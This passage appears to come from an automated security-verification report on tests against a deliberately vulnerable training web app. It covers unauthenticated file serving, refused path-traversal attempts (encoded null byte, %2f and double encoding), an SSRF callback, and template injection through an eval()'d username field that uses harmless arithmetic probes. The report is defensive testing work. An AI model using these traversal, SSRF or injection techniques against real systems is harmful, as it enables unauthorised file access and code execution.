QA interpretation from review 2. Step 2 (observed). Request with %00 encoded null byte in /ftp path was likewise refused by the scope guard, exhausting the retry budget for this payload category.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-042"></a>
<details>
<summary>T-042: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). Agent's claim: Source confirms serveKeyFiles() (routes/keyServer.ts:14) rejects only '/' and otherwise sends any file under encryptionkeys/ with no auth or allow-list check. This was verified live: an unauthenticated GET to /encryptionkeys/jwt.pub (step 9) returned 200 with the raw key file content, proving unauthenticated arbitrary-file disclosure within that directory. However, the required marker-file proof method demands retrieving /juice-shop/verifier-marker.txt via traversal from this endpoint; every traversal-encoded path attempted (../, %2f-encoded, double-encoded) was refused by the controller as an out-of-scope ambiguous path (steps 2,4,6), and a direct non-traversal request for the marker filename inside encryptionkeys/ correctly 404'd (step 3) since the marker isn't stored there. Thus the specific marker_read=true proof could not be produced, though the underlying unauthenticated file-disclosure vulnerability is demonstrated for real key material.
```

**Other observations** (not verified)

```text
Handler serves any file in encryptionkeys/ to unauthenticated callers, confirming the absent-at-sink control described in the finding, but traversal outside that directory could not be tested due to scope restrictions on encoded path segments.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (open). Direct request for verifier-marker.txt returned 404, showing that filename does not exist in encryptionkeys/, but leaves untested whether an actual key filename would be served without authentication.
QA interpretation from review 1. Step 2 (observed). Traversal payloads (raw and encoded dot-segments) were refused by the tool's scope guard as out-of-scope, establishing that traversal could not be exercised within this variant's budget, independent of application behavior.
QA interpretation from review 2. Step 9 (observed). Unauthenticated GET /encryptionkeys/jwt.pub returned 200 with the raw RSA public key file content, directly confirming the handler serves files in encryptionkeys/ with no auth or allow-list check, matching the finding's hypothesis without needing path traversal.
QA interpretation from review 2. Step 3 (observed). A direct (non-traversal) request for the marker filename inside encryptionkeys/ correctly 404'd, confirming the marker file is not stored in that directory and cannot be used to prove this particular finding.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-043"></a>
<details>
<summary>T-043: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source confirms the handler (routes/logfileServer.ts:14) resolves params.file under logs/ with res.sendFile and no auth check, only blocking filenames containing a literal '/'. Step 6 confirms the route is reachable unauthenticated and reaches the filesystem (404 ENOENT for a non-existent plain filename, not a 401/403), showing no auth gate. However, every traversal attempt (dot-segments, %2f, double-encoded %2f) was refused by the tool's scope guard as an ambiguous/encoded path before reaching the target, since the only input location for this route is the URL path itself (no query/body param exists per the route definition). This leaves no permitted way to submit a traversal payload to the marker file and obtain marker_read=true, so the proof method required by this finding (reading /juice-shop/verifier-marker.txt via traversal) could not be executed within the tool's constraints.
```

**Other observations** (not verified)

```text
Handler serves files under logs/ with no authentication (step 6: 404 ENOENT, not 401/403, for an unauthenticated request)
All traversal payloads (dot-segments, single and double URL-encoded %2f) were refused by the transport/scope guard before reaching the target, since the file name is only supplied via the URL path segment for this route
No query/body parameter exists for this route to carry a traversal value outside the path, so the finding's proof method (marker-file via traversal) could not be attempted within allowed request shapes
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source shows handler sends any file under logs/ when params.file lacks a slash, with no allow-list or auth check at the sink.
QA interpretation from review 1. Step 2 (open). Attempted traversal request was refused by the scope guard as an ambiguous encoded path; no runtime confirmation of file exposure or traversal success was obtained.
QA interpretation from review 2. Step 6 (observed). Unauthenticated GET to /support/logs/access.log reached the filesystem sink (404 ENOENT, not 401/403), confirming no auth gate at the handler and that the route resolves file paths under logs/ at runtime.
QA interpretation from review 2. Step 2 (open). All traversal payloads (dot-segments, single and double URL-encoded %2f) were refused by the tool's scope guard as ambiguous paths before reaching the target, leaving no permitted way within this tool's capabilities to submit a traversal payload and read the marker file.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-028"></a>
<details>
<summary>T-028: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The vulnerable branch in routes/dataErasure.ts is gated by utils.isChallengeEnabled(challenges.lfrChallenge). The test POST to '/' with a traversal layout value returned a normal 200 page render (step 5) with no marker_read and no evidence the LFR branch was entered; check_prerequisite (step 11) reports 'not-observed' for the lfrChallenge gate. Without confirming the feature flag is enabled, we cannot distinguish a successful traversal from the default render path ignoring the layout parameter. Budget is exhausted (1 decision remaining) so no further verification could be performed.
```

**Other observations** (not verified)

```text
Response in step 5 was a standard index page (9984 bytes, matches default app shell), not an erasure-result render, suggesting the layout parameter may not have been processed at all.
The route is only reachable via POST / under the /dataerasure mount per server.ts:694, confirmed via read_source (steps 1,10), but the challenge-gated branch state could not be confirmed at runtime.
Runtime prerequisite The POST / request with layout traversal actually entered the LFR branch (isChallengeEnabled(lfrChallenge) true) rather than falling through to default render ignoring layout: not-observed (recorded steps [5]).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 5 (observed). POST to / with traversal layout value returned a normal 200 page render with no marker_read, giving no evidence the LFR branch of dataErasure.ts was entered.
QA interpretation from review 1. Step 11 (open). check_prerequisite confirms the lfrChallenge feature-flag gate state was not-observed, so it cannot be determined whether the vulnerable code path was reachable in this running configuration.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-050"></a>
<details>
<summary>T-050: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
POST /profile/image/url with imageUrl pointing to the Verifier's listener triggered an out-of-band callback carrying the finding's marker, confirming the server performs an unvalidated server-side request to an attacker-controlled URL.
```

**Other observations** (not verified)

```text
Only the controlled callback retrieval was observed; other internal reachability is unproven.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no application screenshot or HTTP image composed by the test agent to show).
```

</details>

<a id="details-t-035"></a>
<details>
<summary>T-035: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 8
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 42
  path: /profile
  hypothesis: 'username field is wrapped in #{...} and passed to eval() in routes/userProfile.ts:90 when usernameXssChallenge
    is enabled; harmless arithmetic placed inside should be evaluated server-side and reflected in the profile page
    username display instead of being treated as literal text.'
```

**Test agent's explanation** (not proof)

```text
The username field is compiled as a Pug template with #{...} content passed through eval() at routes/userProfile.ts:90. Boolean injection controls with arithmetic expressions inside #{...} produced stable, distinct response lengths matching true (multiplication, length 5126) vs false (addition, length 5122) conditions across two repeated pairs, confirming server-side evaluation of attacker-controlled expressions.
```

**Other observations** (not verified)

```text
The vulnerable path requires the usernameXssChallenge config to be enabled, which was confirmed active by the observed behavior.
Derived request: GET /profile, resolved from the source before the test. Reason: server.ts:704 registers it for a handler of routes/userProfile.ts
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no application screenshot or HTTP image composed by the test agent to show).
```

</details>

<a id="details-t-073"></a>
<details>
<summary>T-073: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 9
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 44
  path: /profile
  hypothesis: The username field is eval()'d server-side when it matches /#{(.*)}/ before pug.compile, so updating
    username to 'vrf253d6130#{<expr>}' via POST /profile then viewing GET /profile should show the evaluated arithmetic
    result reflected in the profile page instead of the literal expression.
```

**Test agent's explanation** (not proof)

```text
Server-side template injection via username field confirmed: setting username to 'vrf253d6130#{expr}' caused the profile page's response length to change consistently with the evaluated arithmetic result (multiplication vs addition), with two repeated true/false pairs showing stable, distinct response classes (length 5134 for multiplication results vs 5131 for addition results vs 5124 baseline), matching the eval()-based SSTI mechanism in routes/userProfile.ts:90.
```

**Other observations** (not verified)

```text
Derived request: GET /profile, resolved from the source before the test. Reason: server.ts:704 registers it for a handler of routes/userProfile.ts
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no application screenshot or HTTP image composed by the test agent to show).
```

</details>
